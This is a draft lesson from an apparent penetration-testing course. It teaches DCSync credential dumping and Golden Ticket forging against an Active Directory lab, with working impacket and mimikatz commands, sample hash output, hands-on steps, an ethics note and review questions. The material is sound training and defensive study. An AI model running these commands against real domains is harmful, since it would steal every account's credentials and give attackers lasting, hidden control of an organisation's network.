---
title: DCSync, Golden Ticket, and Domain Dominance
status: draft
level: advanced
time: 90 min
created: 2026-12-20
prerequisites: [07-active-directory/04-credential-access-pth-ptt, 07-active-directory/05-acl-and-delegation]
tools: [impacket-secretsdump, mimikatz, impacket-ticketer]
lab-safe: yes
---

# Lesson 07.06 — DCSync, Golden Ticket, and Domain Dominance

> After this lesson you can extract all domain hashes via DCSync, understand Golden/Silver tickets, and articulate the "own the domain" endgame — all in your lab.

## 1. Concept

Once you reach an account with replication rights (Domain Admin, or anyone with **DS-Replication-Get-Changes**), you can **DCSync**: ask the DC to replicate password data, dumping every hash — including **krbtgt**. With the krbtgt hash you forge a **Golden Ticket**: a self-made TGT for any user, valid until krbtgt is rotated twice. A **Silver Ticket** forges a TGS for one service using that service account's hash.

Analogy: DCSync is convincing the records office to photocopy the master key list. The krbtgt key is the blank from which every badge is cut — a Golden Ticket is a badge you print yourself.

New terms (→ `GLOSSARY.md`): **DCSync**, **krbtgt**, **Golden Ticket**, **Silver Ticket**, **replication rights**, **domain dominance**.

## 2. Why it matters

- **Defender's view:** DCSync shows why DS-Replication rights must be tightly held and why incident response rotates krbtgt *twice*. Golden Tickets are the reason "assume breach" means rebuild, not patch.
- **Attacker's view:** the endgame. DCSync = all credentials; a Golden Ticket = durable, stealthy domain-wide access.

## 3. Essential commands

| Command | What it does |
|---------|--------------|
| `impacket-secretsdump corp/admin@DC -just-dc` | DCSync all domain hashes (remote) |
| `impacket-secretsdump corp/admin@DC -just-dc-user krbtgt` | DCSync just krbtgt |
| `mimikatz "lsadump::dcsync /user:krbtgt"` | DCSync from Windows |
| `impacket-ticketer -nthash <krbtgt> -domain-sid <SID> -domain corp.local Administrator` | Forge a Golden Ticket |
| `mimikatz "kerberos::golden /user:.. /krbtgt:.. /sid:.. /domain:.."` | Golden Ticket (Windows) |
| `export KRB5CCNAME=Administrator.ccache; impacket-psexec -k -no-pass corp/Administrator@DC` | Use the forged ticket |

## 4. Demonstration

**DCSync (needs replication rights — e.g. you reached DA via the chain):**

```bash
impacket-secretsdump corp.local/administrator@192.168.56.10 -hashes :<admin_NT> -just-dc
```

```text
krbtgt:502:aad3b...:1a59bd44fe5bcafb2f1c...:::
Administrator:500:aad3b...:8846f7eaee8fb117...:::
...every account...
```

That dump is the whole domain. Note the **krbtgt** hash and the **domain SID** (from `nxc` or `lookupsid`).

**Forge and use a Golden Ticket:**

```bash
impacket-ticketer -nthash 1a59bd44fe5bcaf... -domain-sid S-1-5-21-111-222-333 -domain corp.local Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass corp.local/Administrator@dc01.corp.local
# C:\> whoami → corp\administrator  (forged, no real login)
```

What to notice: DCSync is the win condition — you now hold every credential. The Golden Ticket is *persistence*: it survives password resets of everyone except krbtgt, and krbtgt is rarely rotated. On the OSCP exam, reaching DCSync/DA on the AD set is "done"; forging tickets is more a CRTO/persistence topic — understand it, demonstrate it in the lab, document it.

## 5. Hands-on practice

Target: *your own AD lab only.*

1. Complete your chain to an account with replication rights.
2. DCSync the domain with `secretsdump -just-dc`; locate krbtgt + Administrator hashes.
3. Find the domain SID.
4. Forge a Golden Ticket with `ticketer`; use it via `psexec -k -no-pass`.
5. Write the full chain (foothold → DA → DCSync) in your lab writeup.

## 6. Verification

- [ ] I DCSynced the domain and obtained krbtgt.
- [ ] I identified the domain SID.
- [ ] I forged and used a Golden Ticket in the lab.
- [ ] I documented the complete compromise chain.

## 7. Check yourself

1. What right does DCSync require?
2. Why is the krbtgt hash the "crown jewel"?
3. What's the difference between a Golden and a Silver ticket?
4. Why must IR rotate krbtgt twice?

(Answers at the bottom.)

## 8. Ethics and safety note

This is total, persistent domain compromise — the most destructive capability in this course. Lab/authorized domains only, and even in an authorized engagement, forging persistence tickets usually needs explicit client sign-off. Never do this outside your own lab without written authorization. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the DCSync output (redacted), SID, ticket forging, and the end-to-end chain to `12-labs/<ad-lab>/`. Commit:

```bash
git add -A && git commit -m "redteam: add ad 07.06 (dcsync golden ticket dominance)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| DCSync "access denied" | No replication rights | Finish the ACL/group chain to DA or DS-Replication |
| Wrong domain SID | Mistyped | Get it from `nxc ... --rid-brute` or `lookupsid` |
| Golden Ticket rejected | Clock skew / wrong SID | Sync time; recheck SID and krbtgt hash |
| `psexec -k` fails | FQDN/ccache not set | Use the DC FQDN; `export KRB5CCNAME` correctly |

## Further reading

- Impacket secretsdump/ticketer; mimikatz dcsync/golden; HackTricks "DCSync" and "Golden Ticket".

## Answers

1. The `DS-Replication-Get-Changes` (and `-All`) right — held by Domain Admins and some service/ACL-granted principals.
2. krbtgt encrypts every TGT, so its hash lets you forge tickets for any user, granting durable domain-wide access.
3. Golden = forged TGT (any user, domain-wide) using krbtgt; Silver = forged TGS for one service using that service's account hash.
4. The ticket lifetime logic means a single rotation still trusts tickets signed by the previous key; two rotations fully invalidate forged Golden Tickets.
